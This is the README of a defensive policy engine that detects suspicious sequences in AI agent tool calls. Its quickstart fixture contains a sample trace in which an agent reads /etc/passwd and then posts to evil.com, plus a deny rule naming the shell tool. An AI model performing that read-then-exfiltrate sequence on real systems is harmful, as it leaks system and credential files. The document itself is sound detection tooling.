# policy-ce-engine
[![ci](https://github.com/xuange-hu/policy-ce-engine/actions/workflows/ci.yml/badge.svg)](https://github.com/xuange-hu/policy-ce-engine/actions/workflows/ci.yml)

**Agent 工具调用的声明式策略引擎——不只是单调用 allowlist，而是匹配「调用序列」。**

零依赖。CEP（复杂事件处理）风格：规则写「先读文件、再 POST 到网络」这种**序列模式**，抓住逐个调用看都合法、连起来才是攻击的行为。

## 安装

```bash
pip install "git+https://github.com/xuange-hu/policy-ce-engine.git"
policy-ce-engine --help  # 装完直接可用；不想装就用 python -m policy_ce_engine
```

## 3 步跑通

```bash
printf '[{"seq":1,"tool":"file.read","resource":"/etc/passwd"},{"seq":2,"tool":"net.post","resource":"evil.com"}]' > /tmp/trace.json
printf '{"deny_tools":["shell"],"sequences":[{"id":"EXFIL","tools":["file.read","net.post"],"verdict":"deny","severity":"high","reason":"read then exfil"}]}' > /tmp/policy.json
python -m policy_ce_engine --trace /tmp/trace.json --policy /tmp/policy.json
python -m policy_ce_engine --trace /tmp/trace.json --policy /tmp/policy.json --format json --fail-on-deny
```

真实输出：

```
policy-ce-engine: 1 decision(s), 1 denied
  deny   high   EXFIL @call#2: read then exfil (matched #1:file.read, #2:net.post)
note: decisions are deterministic over the given sequence; real agents may interleave calls — evaluate complete traces, not prefixes
```

## 为什么不一样

- **序列即策略**：`tools: ["file.read", "net.post"]` 是有序子序列匹配（可不连续），单调用 allowlist 做不到这一点。
- **判定带证据**：`matched #1:file.read, #2:net.post` 直接列出命中的调用号与工具名。
- **三态裁决**：`allow / deny / review`，`--fail-on-deny` 可当运行时门禁。
- **诚实边界**：明确写"只对给定序列确定，real agent 可能交错调用，要评估完整 trace"。

## 验证

```bash
PYTHONPATH=src python -m pytest -q
```

## 扩展方向

- 加时间窗口约束（两次调用间隔 < N 秒才算命中）
- 支持资源模式匹配（glob / 正则）而不只是工具名
- 与 hol-guard 等运行时防火墙互补：本工具做 CI 里的确定性 trace 回放审查

## 同一支舰队

这九个工具共用一套写法：零依赖、确定性、每条结论都带能自己复核的位置（偏移 / 行号 / 指针）。
它们各管一件事，也可以串起来用——报告都是 JSON，喂给下一步不需要适配层。

- [entropy-lens](https://github.com/xuange-hu/entropy-lens) — 字节级香农熵 + HTML 热力图
- [jwt-forensics](https://github.com/xuange-hu/jwt-forensics) — JWT 结构取证
- [constant-time-audit](https://github.com/xuange-hu/constant-time-audit) — 时序侧信道候选点
- [canary-config-diff](https://github.com/xuange-hu/canary-config-diff) — 配置漂移只报改变行为的差异
- [blast-radius](https://github.com/xuange-hu/blast-radius) — 凭据泄露的可达范围
- [attest-chain](https://github.com/xuange-hu/attest-chain) — 声明与产物一致性
- [policy-ce-engine](https://github.com/xuange-hu/policy-ce-engine) — agent 工具调用的序列策略（就是本仓库）
- [prompt-inject-lint](https://github.com/xuange-hu/prompt-inject-lint) — prompt 注入模式静态检查
- [sbom-poison-diff](https://github.com/xuange-hu/sbom-poison-diff) — SBOM 投毒信号对比

要一次性把仓库里所有配置类问题扫成一份 SARIF（含跨引擎互证），用 [seclint](https://github.com/xuange-hu/seclint)。
